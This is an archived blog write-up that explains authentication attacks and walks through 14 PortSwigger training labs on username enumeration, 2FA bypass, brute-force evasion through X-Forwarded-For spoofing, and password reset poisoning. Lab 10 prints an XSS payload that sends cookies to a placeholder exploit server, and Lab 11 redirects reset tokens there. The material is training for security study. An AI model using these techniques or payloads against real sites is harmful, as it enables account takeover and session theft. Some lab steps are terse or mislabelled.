# Authentication

- **Source URL:** https://medium.com/@520hazem/authentication-ac63cf7ed785?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250324204344/https://medium.com/@520hazem/authentication-ac63cf7ed785?source=rss------bug_bounty-5
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9153 (id 9153)
- **Method:** trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 1. Definition

Authentication is the process of verifying the identity of a user, system, or entity attempting to access a resource, system, or application. It ensures that only authorized individuals or systems can gain access to protected data or functionalities. Authentication typically involves one or more of the following factors:

- **Something you know** (e.g., passwords, PINs)
- **Something you have** (e.g., security tokens, smartphones)
- **Something you are** (e.g., biometrics like fingerprints or facial recognition)

Common authentication mechanisms include:

- **Single-Factor Authentication (SFA):** Using one factor, such as a password.
- **Multi-Factor Authentication (MFA):** Combining two or more factors for enhanced security.
- **OAuth, SAML, and OpenID Connect:** Protocols for federated authentication.

# 2. Exploitation

Attackers often target authentication mechanisms to gain unauthorized access. Common exploitation techniques include:

- **Brute Force Attacks:** Repeatedly guessing passwords until the correct one is found.
- **Credential Stuffing:** Using leaked credentials from other breaches to gain access.
- **Phishing:** Tricking users into revealing their credentials via fake login pages or emails.
- **Session Hijacking:** Stealing session tokens or cookies to impersonate a user.
- **Weak Password Policies:** Exploiting weak or default passwords.
- **Man-in-the-Middle (MitM) Attacks:** Intercepting authentication data during transmission.
- **Exploiting Misconfigurations:** Targeting improperly configured authentication systems (e.g., missing MFA, weak encryption).

# 3. Impact

Successful exploitation of authentication vulnerabilities can lead to severe consequences, including:

- **Unauthorized Access:** Attackers can gain access to sensitive data, systems, or functionalities.
- **Data Breaches:** Compromise of personally identifiable information (PII), financial data, or intellectual property.
- **Account Takeover (ATO):** Attackers can impersonate users, leading to fraud or misuse of accounts.
- **Privilege Escalation:** Gaining higher-level access to systems or applications.
- **Reputation Damage:** Loss of trust from customers or users due to security incidents.
- **Financial Losses:** Costs associated with incident response, regulatory fines, and lost business.

# 4. Mitigation

To secure authentication mechanisms, organizations should implement the following best practices:

- **Strong Password Policies:** Enforce complex passwords and regular password changes.
- **Multi-Factor Authentication (MFA):** Require additional verification steps beyond passwords.
- **Account Lockout Mechanisms:** Temporarily lock accounts after multiple failed login attempts.
- **Encryption:** Use strong encryption (e.g., HTTPS, TLS) to protect authentication data in transit.
- **Rate Limiting:** Prevent brute force attacks by limiting login attempts.
- **User Education:** Train users to recognize phishing attempts and use strong passwords.
- **Session Management:** Implement secure session handling, including token expiration and secure cookies.
- **Regular Audits:** Conduct security assessments to identify and fix vulnerabilities.
- **Zero Trust Architecture:** Verify every access request, regardless of origin.
- **Use of Modern Protocols:** Implement OAuth 2.0, OpenID Connect, or SAML for secure authentication.

# Now after we got some information about access control We’re going to solve labs in PortSwigger.

Lab 1: Username enumeration via different responses

- At first we send a random username and password.
- And send the request to the intruder and click on the user name and press add and the word list in the payload.

- And start the attack.
- And we will notice that one request has a unique length response, and we check the response; he says that it is an incorrect password, which means it is the correct username.

- So send this to the intruder, click on the password, press add, add the password word list, and start the attack.
- And we got 302, which means it is true.

- Log in, and you solve the lab.

Lab 2: 2FA simple bypass

- You just log in as wiener.
- The server will send a 2FA code to your email. After you enter the code, the error will redirect you to [https://your_lab_id.web-security-academy.net/my-account?id=wiener](https://web.archive.org/web/20250324204344/https://your_lab_id.web-security-academy.net/my-account?id=wiener.)
- So we log in to Carlos, and when the server asks us for the code, we will bypass it by entering [https://0a0f000404b808ee8297d87300010054.web-security-academy.net/my-account?id=carlos](https://web.archive.org/web/20250324204344/https://0a0f000404b808ee8297d87300010054.web-security-academy.net/my-account?id=carlos.)
- And you solve the lab

Lab 3: Password reset broken logic

- We reset the password for wiener.
- And send the request to the repeater and change the name from wiener to carlos and log in to Carlos.

- And you solve the lab

Lab 4: Username enumeration via subtly different responses

- Go and enter a random username and password.
- And send the request to the intruder and add the username and enter the word list of the username and start the attack.
- And we want to make sure that all responses are the same, so we take invalid usernames or passwords. As a sign to make sure
- Follow these steps. Click on the Settings tab to open the Settings side panel. Under Grep — Extract, click Add. In the dialog that appears, scroll down through the response until you find the error message invalid username or password. Use the mouse to highlight the text content of the message. The other settings will be automatically adjusted. Click OK and then start the attack.

- And repeat the attack, and you will notice this in results.

- So, AIX, it is a true username for me; it is unique.
- Now enter the password wordlist.
- And we get 302.

- Log in, and you solve the lab.

Lab 5: Username enumeration via response timing

- Now we are going to understand the way that the server validates if the user exists or not.
- If we send the username wiener and a false password, the server will take a while to respond, but if we send a false username and false password, he will respond faster.
- So we will add the username wordlist and X-Forwarded-For to change my IP to avoid the block and add a long wrong password to notice the time of response.
- Here we go.

- I make X-Forwarded-For from 1 to 103, and I make a long wrong password to make the true username have a unique response.

- As we see, the valid username has a long response.
- We take it and send it to the intruder to guess the password, and we make a new X-Forwarded-For range from 103 to 203.

- And we find the true password login and we done

Lab 6: Broken brute-force protection, IP block

- In this lab we want to work smart, not hard.
- In this lab, you have 3 attempts to log in; after this, you will not be able to log in for 1 minute.
- But if we log in as whoever the account we already have and try to log in as Carlos with the wrong password, the server will not block us.
- So we are going to do 2 payloads.
- Username payload will be wiener\_carlos, wiener\_carlos… 100 times

- And the password payload will be like this:
- In this way the server will not block us.
- And start the attack.
- And I find the right password for Carlos.

Lab 7: Username enumeration via account lock

- In this lab the server does not block us.
- So we will use a cluster bomb attack; we set the username payload and password payload.
- And start the attack.
- In the result, we look to the shortest length like that.

- And we find it
- Login and you solve the lab

Lab 8: 2FA broken logic

- When you log in to your account, the server will send you a 2FA code.
- After you put in the 2FA code, you can log in to your account.
- So how are we going to log in to Carlos’s account if we just have a username?
- So step one: we notice when I enter a valid 2FA code, I get 302, and the code consists of 4 digits.
- So I’m going to do a brute force but change the name from wiener to Carlos.

- And we got the true code.
- Now go and log in as Wiener, and when he asks for the 2FA code, put in the code we get and intercept the request like that.

• And change the name to Carlos.

• And you solve the lab

Lab 9: Brute-forcing a stay-logged-in cookie

- Log in to your account, and when you want to enter the ZFACode, turn intercept on.
- Send the request to the intruder and change the name to Carlos and make the payload brute force like this.

- And you will get 302; it is your 2FA code.

- Click in response and choose show in response
- And you solve the lab

# Lab 10: Offline password cracking

- Log in to your account and press “stay logged in.
- This lab has XSS sorted.
- So we are going to leave this comment in the post.
- `<script>document.location=”//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/”+document.cookie</script>`
- And when we go to access the log
- We will see a stay-logged-in cookie.
- Copy it and go to the login request.

- And change the name to Carlos and paste the stay-login cookie and delete the session cookie.
- Now go decode the stay-login.

- And go to the hash ID to get the password.

- It is MD5.
- And the password is onceuponatime.
- Go log in and delete Carlos.

- and you solve the lab

Lab 11: **Password reset poisoning via middleware**

- We click in reset password for wiener
- And send this request to repeater

- And add X-Forwarded-Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net
- And change the name to carlos and send the request
- In exploit server go to access log and you will notice forgot-password-token for carlos

- Copy the token
- And now go and send this request to repeater

- And paste your carlos token and delete the session
- And login to carlos with the new password and you solve the lab

Lab 12 : Password brute-force via password change

- Login to you account and create anew password
- If you enter a wrong current password you will kickout ,and if you enter true current password and tow different new password you will not kickout
- So send the request to intruder and change the name and add the password payload and tow different new password
- Or you can enter a match new password i solve the lab like this

- And the new password is 123
- If you wanna to solve the lab like portswigger your request should be look like this

- And carlos password is daniel

• And you solve the lab

Lab 13: Broken brute-force protection, multiple credentials per request

- Go and try to login send carlos and random password
- Check the request

- Here we gonna to try a new way to get access to carlos
- Send the request to repater and make it like this

- Go to ai and ask him to make script like this
“username”:”carlos”,”password”:\[“123456”,”password”, \] and add the wordlist
- And you solve the lab

Lab 14: 2FA bypass using a brute-force attack

- Login to carlos and enter random 4 digit
- And send the request to intruder and make it send on 1 request like this

- And wait for 302 and you solve the lab
